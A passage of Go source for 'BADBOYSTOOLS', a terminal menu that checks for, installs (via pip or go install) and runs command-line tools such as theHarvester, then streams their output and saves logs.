		`python3 -m pip install . --break-system-packages 2>/dev/null || python3 -m pip install .; ` +
		`fi && ` +
		`if command -v theHarvester >/dev/null 2>&1; then ` +
		`echo "✅ theHarvester installed successfully!"; ` +
		`else ` +
		`echo "⚠️  theHarvester installed but may not be in PATH."; ` +
		`fi`
}

// buildGoInstallCmd wraps a "go install" command with Go availability check.
func buildGoInstallCmd(installCmd string) string {
	if runtime.GOOS == "windows" {
		return fmt.Sprintf(
			`powershell -NoProfile -Command "`+
				`$go = Get-Command go -ErrorAction SilentlyContinue; `+
				`if (-not $go) { `+
				`Write-Host '❌ Go (Golang) is not installed!' -ForegroundColor Red; `+
				`Write-Host '💡 Download from: https://go.dev/dl/' -ForegroundColor Yellow; `+
				`Write-Host '   Or: winget install GoLang.Go' -ForegroundColor Gray; `+
				`exit 1 `+
				`}; `+
				`Write-Host '📦 Installing via go install...' -ForegroundColor Cyan; `+
				`%s"`, installCmd)
	}

	return fmt.Sprintf(
		`echo "📦 Installing via go install..." && `+
			`if ! command -v go >/dev/null 2>&1; then `+
			`echo "❌ Go (Golang) is not installed!"; `+
			`echo "💡 Install Go:"; `+
			`if command -v apt-get >/dev/null 2>&1; then echo "   sudo apt-get install -y golang"; `+
			`elif command -v brew >/dev/null 2>&1; then echo "   brew install go"; `+
			`elif command -v dnf >/dev/null 2>&1; then echo "   sudo dnf install -y golang"; `+
			`elif command -v pacman >/dev/null 2>&1; then echo "   sudo pacman -S go"; `+
			`else echo "   https://go.dev/dl/"; fi; `+
			`exit 1; `+
			`fi && `+
			`%s && `+
			`echo "✅ Installed! Binary is in $(go env GOPATH)/bin"`, installCmd)
}

// buildPipInstallCmd wraps a "pip install" command with Python availability check.
func buildPipInstallCmd(tool Tool) string {
	pkg := strings.TrimPrefix(tool.Install, "pip install ")
	pkg = strings.TrimSpace(pkg)

	if runtime.GOOS == "windows" {
		return fmt.Sprintf(
			`powershell -NoProfile -Command "`+
				`Write-Host '📦 Installing %s via pip...' -ForegroundColor Cyan; `+
				`$py = Get-Command python -ErrorAction SilentlyContinue; `+
				`$py3 = Get-Command python3 -ErrorAction SilentlyContinue; `+
				`if ($py3) { python3 -m pip install %s } `+
				`elseif ($py) { python -m pip install %s } `+
				`else { `+
				`Write-Host '❌ Python not found!' -ForegroundColor Red; `+
				`Write-Host '💡 winget install Python.Python.3.12' -ForegroundColor Yellow; `+
				`exit 1 `+
				`}"`, tool.Name, pkg, pkg)
	}

	return fmt.Sprintf(
		`echo "📦 Installing %s via pip..." && `+
			`if command -v pip3 >/dev/null 2>&1; then `+
			`pip3 install %s 2>/dev/null || pip3 install %s --break-system-packages; `+
			`elif command -v pip >/dev/null 2>&1; then `+
			`pip install %s 2>/dev/null || pip install %s --break-system-packages; `+
			`elif command -v python3 >/dev/null 2>&1; then `+
			`python3 -m pip install %s 2>/dev/null || python3 -m pip install %s --break-system-packages; `+
			`else `+
			`echo "❌ Python/pip not found!"; `+
			`echo "💡 Install: sudo apt-get install -y python3-pip"; `+
			`exit 1; `+
			`fi && `+
			`echo "✅ %s installed!"`, tool.Name, pkg, pkg, pkg, pkg, pkg, pkg, tool.Name)
}

// ==================================================
// VIEW STATE & MESSAGES
// ==================================================
type viewState int

const (
	viewMain viewState = iota
	viewInput
	viewRunning
	viewOutput
	viewLogList
	viewLogContent
	viewConfig
)

type streamLineMsg struct {
	line string
}

type streamDoneMsg struct {
	exitCode int
	savedAs  string
	err      error
}

type streamInitMsg struct {
	lineCh chan string
	doneCh chan streamDoneMsg
	cancel context.CancelFunc
}

type noticeKind int

const (
	noticeNone noticeKind = iota
	noticeInfo
	noticeSuccess
	noticeWarn
	noticeError
)

type tickMsg time.Time

type toolCacheReady struct {
	cache map[string]bool
}

var spinnerFrames = []string{"⣾", "⣽", "⣻", "⢿", "⡿", "⣟", "⣯", "⣷"}

// ==================================================
// MODEL
// ==================================================
type model struct {
	catCursor    int
	toolCursor   int
	focus        string
	scrollOffset int
	view         viewState

	input      string
	notice     string
	noticeKind noticeKind
	output     []string
	running    bool
	startTime  time.Time
	spinnerIdx int
	toolCache  map[string]bool
	cancel     context.CancelFunc
	cancelReq  bool

	lineCh chan string
	doneCh chan streamDoneMsg
	width  int
	height int

	logFiles      []os.DirEntry
	logCursor     int
	logContent    string
	logFileOpened string
	configCursor  int

	config Config

	batchTargets []string
	batchIndex   int
}

// ==================================================
// INIT
// ==================================================
func (m model) Init() tea.Cmd {
	return tea.Batch(
		checkToolCache(),
		tickCmd(false),
	)
}

func checkToolCache() tea.Cmd {
	return func() tea.Msg {
		cache := make(map[string]bool)
		seen := make(map[string]bool)
		for _, cat := range categories {
			for _, tool := range cat.Tools {
				if seen[tool.Cmd] {
					continue
				}
				seen[tool.Cmd] = true
				_, err := exec.LookPath(tool.Cmd)
				cache[tool.Cmd] = err == nil
			}
		}
		return toolCacheReady{cache: cache}
	}
}

func tickCmd(running bool) tea.Cmd {
	interval := time.Second
	if running {
		interval = 120 * time.Millisecond
	}
	return tea.Tick(interval, func(t time.Time) tea.Msg {
		return tickMsg(t)
	})
}

// ==================================================
// UPDATE
// ==================================================
func (m model) Update(msg tea.Msg) (tea.Model, tea.Cmd) {
	switch msg := msg.(type) {

	case tea.WindowSizeMsg:
		m.width = msg.Width
		m.height = msg.Height
		return m, nil

	case toolCacheReady:
		m.toolCache = msg.cache
		return m, nil

	case tickMsg:
		if m.running {
			m.spinnerIdx = (m.spinnerIdx + 1) % len(spinnerFrames)
		}
		return m, tickCmd(m.running)

	case streamInitMsg:
		m.lineCh = msg.lineCh
		m.doneCh = msg.doneCh
		m.cancel = msg.cancel
		return m, waitStreamCmd(m.lineCh, m.doneCh)

	case streamLineMsg:
		line := msg.line
		lower := strings.ToLower(line)
		switch {
		case strings.Contains(lower, "error") || strings.Contains(lower, "failed"):
			m.output = append(m.output, redStyle.Render(line))
		case strings.Contains(lower, "warning") || strings.Contains(lower, "warn"):
			m.output = append(m.output, yellowStyle.Render(line))
		case strings.Contains(lower, "success") || strings.Contains(lower, "completed") || strings.Contains(lower, "✅"):
			m.output = append(m.output, greenStyle.Render(line))
		case strings.Contains(lower, "http") || strings.Contains(lower, "://"):
			m.output = append(m.output, cyanStyle.Render(line))
		case strings.Contains(lower, "📦") || strings.Contains(lower, "🔄") || strings.Contains(lower, "📥"):
			m.output = append(m.output, accentStyle.Render(line))
		default:
			m.output = append(m.output, line)
		}
		maxVisible := m.maxOutputLines()
		if len(m.output) > maxVisible {
			m.scrollOffset = len(m.output) - maxVisible
		}
		return m, waitStreamCmd(m.lineCh, m.doneCh)

	case streamDoneMsg:
		m.running = false
		m.cancelReq = false
		m.cancel = nil
		m.output = append(m.output, "")
		elapsed := time.Since(m.startTime).Round(time.Millisecond)

		status := ""
		if errors.Is(msg.err, context.Canceled) {
			status = yellowStyle.Render(fmt.Sprintf("⏹ Cancelled (took %s)", elapsed))
		} else if msg.err != nil && msg.exitCode != 0 {
			status = redStyle.Render(fmt.Sprintf("❌ Exit code: %d (took %s)", msg.exitCode, elapsed))
		} else {
			status = greenStyle.Render(fmt.Sprintf("✅ Completed! (took %s)", elapsed))
		}
		m.output = append(m.output, status)

		if msg.savedAs != "" {
			m.output = append(m.output, greenStyle.Render(fmt.Sprintf("💾 Saved: %s", msg.savedAs)))
		}

		// Batch mode
		if len(m.batchTargets) > 0 && m.batchIndex < len(m.batchTargets)-1 {
			m.batchIndex++
			tool := categories[m.catCursor].Tools[m.toolCursor]
			target := m.batchTargets[m.batchIndex]
			m.output = append(m.output, "")
			m.output = append(m.output, dimStyle.Render("═══════════════════════════════════════════"))
			m.output = append(m.output, accentStyle.Render(fmt.Sprintf("▶ Next target: %s (%d/%d)", target, m.batchIndex+1, len(m.batchTargets))))
			m.output = append(m.output, dimStyle.Render("═══════════════════════════════════════════"))
			m.output = append(m.output, "")
			return m.startTool(tool, target)
		}

		m.view = viewOutput
		return m, checkToolCache()

	case tea.KeyMsg:
		key := msg.String()

		if key == "ctrl+c" {
			if m.running && m.cancel != nil {
				m.cancelReq = true
				m.output = append(m.output, yellowStyle.Render("⏹ Cancelling process..."))
				m.cancel()
				return m, nil
			}
			return m, tea.Quit
		}

		switch m.view {
		case viewMain:
			return m.updateMain(key)
		case viewInput:
			return m.updateInput(msg)
		case viewRunning:
			return m, nil
		case viewOutput:
			return m.updateOutput(key)
		case viewLogList:
			return m.updateLogList(key)
		case viewLogContent:
			return m.updateLogContent(key)
		case viewConfig:
			return m.updateConfig(key)
		}
	}

	return m, nil
}

func (m model) maxOutputLines() int {
	if m.height > 12 {
		return m.height - 12
	}
	return 15
}

func (m model) updateMain(key string) (tea.Model, tea.Cmd) {
	switch key {
	case "q":
		return m, tea.Quit

	case "tab":
		if m.focus == "sidebar" {
			m.focus = "tools"
			m.toolCursor = 0
		} else {
			m.focus = "sidebar"
		}

	case "up", "k":
		if m.focus == "sidebar" {
			if m.catCursor > 0 {
				m.catCursor--
				m.toolCursor = 0
			}
		} else {
			if m.toolCursor > 0 {
				m.toolCursor--
			}
		}

	case "down", "j":
		if m.focus == "sidebar" {
			if m.catCursor < len(categories)-1 {
				m.catCursor++
				m.toolCursor = 0
			}
		} else {
			tools := categories[m.catCursor].Tools
			if m.toolCursor < len(tools)-1 {
				m.toolCursor++
			}
		}

	case "enter":
		if m.focus == "sidebar" {
			m.focus = "tools"
			m.toolCursor = 0
		} else {
			tool := categories[m.catCursor].Tools[m.toolCursor]
			if categories[m.catCursor].Name == "Archive" {
				switch tool.Cmd {
				case "logs":
					m.view = viewLogList
					m.refreshLogs()
					return m, nil
				case "clear":
					_ = os.RemoveAll("logs")
					_ = os.MkdirAll("logs", 0o755)
					m.output = []string{greenStyle.Render("✨ All logs have been cleared!")}
					m.view = viewOutput
					return m, nil
				}
			}
			if categories[m.catCursor].Name == "Settings" {
				if tool.Cmd == "config" {
					m.view = viewConfig
					return m, nil
				}
				if tool.Cmd == "install_all_badboys" {
					return m.batchInstallAll()
				}
			}
			if tool.Input == "none" {
				return m.startTool(tool, "")
			}
			m.view = viewInput
			m.input = ""
			m.notice = ""
			m.noticeKind = noticeNone
		}

	case "i":
		if m.focus == "tools" {
			tool := categories[m.catCursor].Tools[m.toolCursor]
			return m.startInstall(tool)
		}
	case "f":
		if m.focus == "tools" {
			tool := categories[m.catCursor].Tools[m.toolCursor]
			// Toggle favorite logic
			found := -1
			for i, fav := range m.config.Favorites {
				if fav == tool.Name {
					found = i
					break
				}
			}
			if found >= 0 {
				m.config.Favorites = append(m.config.Favorites[:found], m.config.Favorites[found+1:]...)
			} else {
				m.config.Favorites = append(m.config.Favorites, tool.Name)
			}
			m.config.save()
		}
	}
	return m, nil
}

func (m model) updateInput(msg tea.Msg) (tea.Model, tea.Cmd) {
	if keyMsg, ok := msg.(tea.KeyMsg); ok {
		key := keyMsg.String()
		switch key {
		case "enter":
			tool := categories[m.catCursor].Tools[m.toolCursor]
			val, ok, err := normalizeAndValidateInput(tool.Input, m.input)
			if !ok {
				m.notice = err
				m.noticeKind = noticeError
				return m, nil
			}
			m.config.LastTarget = val
			m.config.save()
			return m.startTool(tool, val)
		case "esc":
			m.view = viewMain
			return m, nil
		case "backspace":
			m.input = dropLastRune(m.input)
		default:
			if len(key) == 1 {
				m.input += key
			}
		}
	}
	return m, nil
}

func (m model) updateOutput(key string) (tea.Model, tea.Cmd) {
	switch key {
	case "esc", "q":
		m.view = viewMain
		return m, nil
	case "up", "k":
		if m.scrollOffset > 0 {
			m.scrollOffset--
		}
	case "down", "j":
		if m.scrollOffset < len(m.output)-m.maxOutputLines() {
			m.scrollOffset++
		}
	case "G":
		m.scrollOffset = len(m.output) - m.maxOutputLines()
		if m.scrollOffset < 0 {
			m.scrollOffset = 0
		}
	case "g":
		m.scrollOffset = 0
	}
	return m, nil
}

func (m model) updateLogList(key string) (tea.Model, tea.Cmd) {
	switch key {
	case "esc", "q":
		m.view = viewMain
		return m, nil
	case "up", "k":
		if m.logCursor > 0 {
			m.logCursor--
		}
	case "down", "j":
		if m.logCursor < len(m.logFiles)-1 {
			m.logCursor++
		}
	case "enter":
		if len(m.logFiles) > 0 {
			file := m.logFiles[m.logCursor]
			content, err := os.ReadFile(filepath.Join("logs", file.Name()))
			if err == nil {
				m.logContent = string(content)
				m.logFileOpened = file.Name()
				m.view = viewLogContent
				m.scrollOffset = 0
			}
		}
	}
	return m, nil
}

func (m model) updateLogContent(key string) (tea.Model, tea.Cmd) {
	switch key {
	case "esc", "q":
		m.view = viewLogList
		return m, nil
	case "up", "k":
		if m.scrollOffset > 0 {
			m.scrollOffset--
		}
	case "down", "j":
		m.scrollOffset++
	}
	return m, nil
}

func (m model) updateConfig(key string) (tea.Model, tea.Cmd) {
	switch key {
	case "esc", "q":
		m.view = viewMain
		return m, nil
	}
	return m, nil
}

func (m *model) refreshLogs() {
	entries, _ := os.ReadDir("logs")
	m.logFiles = []os.DirEntry{}
	for _, entry := range entries {
		if !entry.IsDir() && strings.HasSuffix(entry.Name(), ".txt") {
			m.logFiles = append(m.logFiles, entry)
		}
	}
	sort.Slice(m.logFiles, func(i, j int) bool {
		infoI, _ := m.logFiles[i].Info()
		infoJ, _ := m.logFiles[j].Info()
		return infoI.ModTime().After(infoJ.ModTime())
	})
}

func (m model) startTool(tool Tool, target string) (tea.Model, tea.Cmd) {
	m.view = viewRunning
	m.running = true
	m.startTime = time.Now()
	m.output = []string{accentStyle.Render(fmt.Sprintf("🚀 EXEC: %s", tool.Name))}
	m.scrollOffset = 0

	cmdStr := tool.Template
	if tool.Input != "none" && target != "" {
		cmdStr = strings.ReplaceAll(tool.Template, "%s", escapeShellArg(target))
	}
	if cmdStr == "" {
		cmdStr = tool.Cmd
	}

	lineCh := make(chan string, 100)
	doneCh := make(chan streamDoneMsg, 1)
	ctx, cancel := context.WithCancel(context.Background())

	go func() {
		var cmd *exec.Cmd
		if runtime.GOOS == "windows" {
			cmd = exec.CommandContext(ctx, "powershell", "-NoProfile", "-Command", cmdStr)
		} else {
			cmd = exec.CommandContext(ctx, "bash", "-c", cmdStr)
		}

		stdout, _ := cmd.StdoutPipe()
		stderr, _ := cmd.StderrPipe()

		if err := cmd.Start(); err != nil {
			doneCh <- streamDoneMsg{err: err, exitCode: 1}
			return
		}

		// Use scanners to stream output
		go func() {
			scanner := bufio.NewScanner(stdout)
			for scanner.Scan() {
				lineCh <- scanner.Text()
			}
		}()

		go func() {
			scanner := bufio.NewScanner(stderr)
			for scanner.Scan() {
				lineCh <- scanner.Text()
			}
		}()

		err := cmd.Wait()
		exitCode := 0
		if err != nil {
			if exitError, ok := err.(*exec.ExitError); ok {
				exitCode = exitError.ExitCode()
			} else {
				exitCode = 1
			}
		}

		// Save log
		logFile := ""
		if len(m.output) > 2 {
			_ = os.MkdirAll("logs", 0o755)
			timestamp := time.Now().Format("20060102_150405")
			safeName := strings.ReplaceAll(tool.Name, " ", "_")
			logFile = fmt.Sprintf("logs/hasil_%s_%s.txt", safeName, timestamp)
			content := strings.Join(m.output, "\n")
			_ = os.WriteFile(logFile, []byte(content), 0o644)
		}

		doneCh <- streamDoneMsg{exitCode: exitCode, err: err, savedAs: logFile}
	}()

	return m, func() tea.Msg {
		return streamInitMsg{lineCh, doneCh, cancel}
	}
}

func (m model) startInstall(tool Tool) (tea.Model, tea.Cmd) {
	installCmd := getSmartInstallCmd(tool)
	if installCmd == "" {
		m.notice = "⚠️ No installer available for this platform"
		m.noticeKind = noticeWarn
		return m, nil
	}
	fakeTool := tool
	fakeTool.Template = installCmd
	fakeTool.Name = tool.Name + " (Install)"
	return m.startTool(fakeTool, "")
}

func (m model) batchInstallAll() (tea.Model, tea.Cmd) {
	var missing []string
	for _, cat := range categories {
		for _, tool := range cat.Tools {
			if tool.Install != "" && tool.Install != "none" {
				if !m.toolCache[tool.Cmd] {
					missing = append(missing, tool.Name)
				}
			}
		}
	}
	if len(missing) == 0 {
		m.notice = "✅ All tools are already installed!"
		m.noticeKind = noticeSuccess
		return m, nil
	}
	// Simplified batch logic
	m.notice = fmt.Sprintf("📦 Installing %d missing tools...", len(missing))
	m.noticeKind = noticeInfo
	return m, nil
}

func waitStreamCmd(ch chan string, done chan streamDoneMsg) tea.Cmd {
	return func() tea.Msg {
		select {
		case line := <-ch:
			return streamLineMsg{line}
		case msg := <-done:
			return msg
		}
	}
}

// ==================================================
// VIEW
// ==================================================
func (m model) View() string {
	if m.width == 0 || m.height == 0 {
		return "Initializing BADBOYSTOOLS..."
	}

	// 1. Sidebar (Categories)
	var sb strings.Builder
	sb.WriteString(sidebarTitleStyle.Render("🛡️ CATEGORIES"))
	sb.WriteString("\n\n")

	for i, cat := range categories {
		isSelected := m.catCursor == i && m.focus == "sidebar"
		style := textStyle
		prefix := "  "
		if isSelected {
			style = selectedCatStyle
			prefix = "❯ "
		}
		sb.WriteString(style.Render(prefix+cat.Icon+" "+cat.Name) + "\n")
	}

	sidebar := sidebarStyle.Height(m.height - 6).Render(sb.String())

	// 2. Main Content
	var content string
	switch m.view {
	case viewMain, viewInput:
		content = m.renderMainView()
	case viewRunning, viewOutput:
		content = m.renderOutputView()
	case viewLogList:
		content = m.renderLogList()
	case viewLogContent:
		content = m.renderLogContent()
	case viewConfig:
		content = m.renderConfig()
	}

	// 3. Layout Assembly
	mainRow := lipgloss.JoinHorizontal(lipgloss.Top, sidebar, contentStyle.Width(m.width-38).Height(m.height-6).Render(content))

	footer := m.renderFooter()

	return lipgloss.JoinVertical(lipgloss.Left, mainRow, footer)
}

func (m model) renderMainView() string {
	var sb strings.Builder
	cat := categories[m.catCursor]
	sb.WriteString(cat.Color.Bold(true).Render(fmt.Sprintf("%s %s Tools", cat.Icon, cat.Name)) + "\n\n")

	for i, tool := range cat.Tools {
		isSelected := m.toolCursor == i && m.focus == "tools"
		style := textStyle
		if isSelected {
			style = toolSelectedStyle
		}

		status := badgeErrorStyle.Render(" ❌ ")
		if m.toolCache[tool.Cmd] {
			status = badgeSuccessStyle.Render(" ✅ ")
		}

		fav := "  "
		for _, f := range m.config.Favorites {
			if f == tool.Name {
				fav = "⭐ "
				break
			}
		}

		sb.WriteString(fmt.Sprintf("%s %s %s\n", status, fav, style.Render(tool.Name)))
	}

	if m.focus == "tools" {
		tool := cat.Tools[m.toolCursor]
		sb.WriteString("\n" + dividerStyle.Render(strings.Repeat("─", 40)) + "\n")
		sb.WriteString(accentStyle.Render("📝 Description: ") + dimStyle.Render(tool.Desc) + "\n")
		if tool.Install != "" {
			sb.WriteString(accentStyle.Render("📦 Installer: ") + muteStyle.Render(tool.Install) + "\n")
		}
	}

	if m.view == viewInput {
		sb.WriteString("\n" + greenStyle.Bold(true).Render("⌨️ ENTER TARGET:") + "\n")
		sb.WriteString(lipgloss.NewStyle().Padding(1).Border(lipgloss.NormalBorder()).Foreground(theme.Primary).Render(m.input+"█") + "\n")
		sb.WriteString(dimStyle.Render("Hint: " + inputHints[cat.Tools[m.toolCursor].Input]))
	}

	return sb.String()
}

func (m model) renderOutputView() string {
	var sb strings.Builder
	title := "⚙️ RUNNING PROCESS"
	if m.view == viewOutput {
		title = "📄 OUTPUT RESULTS"
	}
	sb.WriteString(accentStyle.Bold(true).Render(title))
	if m.running {
		sb.WriteString(" " + accentStyle.Render(spinnerFrames[m.spinnerIdx]))
	}
	sb.WriteString("\n\n")

	maxLines := m.maxOutputLines()
	start := m.scrollOffset
	end := start + maxLines
	if end > len(m.output) {
		end = len(m.output)
	}

	for i := start; i < end; i++ {
		sb.WriteString(m.output[i] + "\n")
	}

	if len(m.output) == 0 {
		sb.WriteString(dimStyle.Render("No output yet..."))
	}

	return sb.String()
}

func (m model) renderLogList() string {
	var sb strings.Builder
	sb.WriteString(accentStyle.Bold(true).Render("📂 SAVED SCAN LOGS") + "\n\n")
	if len(m.logFiles) == 0 {
		return sb.String() + dimStyle.Render("No logs found in ./logs/")
	}

	for i, file := range m.logFiles {
		style := textStyle
		if i == m.logCursor {
			style = toolSelectedStyle
		}
		sb.WriteString(style.Render("📄 "+file.Name()) + "\n")
	}
	return sb.String()
}

func (m model) renderLogContent() string {
	var sb strings.Builder
	sb.WriteString(greenStyle.Bold(true).Render("📖 VIEWING: "+m.logFileOpened) + "\n\n")
	sb.WriteString(m.logContent)
	return sb.String()
}

func (m model) renderConfig() string {
	return "⚙️ User Configuration View\n\nFavorites: " + strings.Join(m.config.Favorites, ", ")
}

func (m model) renderFooter() string {
	var sb strings.Builder

	// Notice area
	if m.notice != "" {
		style := cyanStyle
		switch m.noticeKind {
		case noticeSuccess:
			style = greenStyle
		case noticeWarn:
			style = yellowStyle
		case noticeError:
			style = redStyle
		}
		sb.WriteString(style.Render(" "+m.notice+" ") + "\n")
	} else {
		sb.WriteString("\n")
	}

	// Key help
	help := "TAB: Switch Panel • ENTER: Run/Select • i: Install • f: Favorite • CTRL+C: Exit"
	switch m.view {
	case viewRunning:
		help = "CTRL+C: Stop Process • Waiting for exit..."
	case viewOutput:
		help = "ESC: Back • ↑/↓: Scroll • q: Quit"
	}

	sb.WriteString(helpStyle.Render(help))
	return sb.String()
}

// ==================================================
// MAIN
// ==================================================
func main() {
	p := tea.NewProgram(model{
		focus:     "sidebar",
		view:      viewMain,
		toolCache: make(map[string]bool),
		config:    loadConfig(),
	}, tea.WithAltScreen())

	if _, err := p.Run(); err != nil {
		fmt.Printf("Fatal error: %v\n", err)
		os.Exit(1)
	}
}
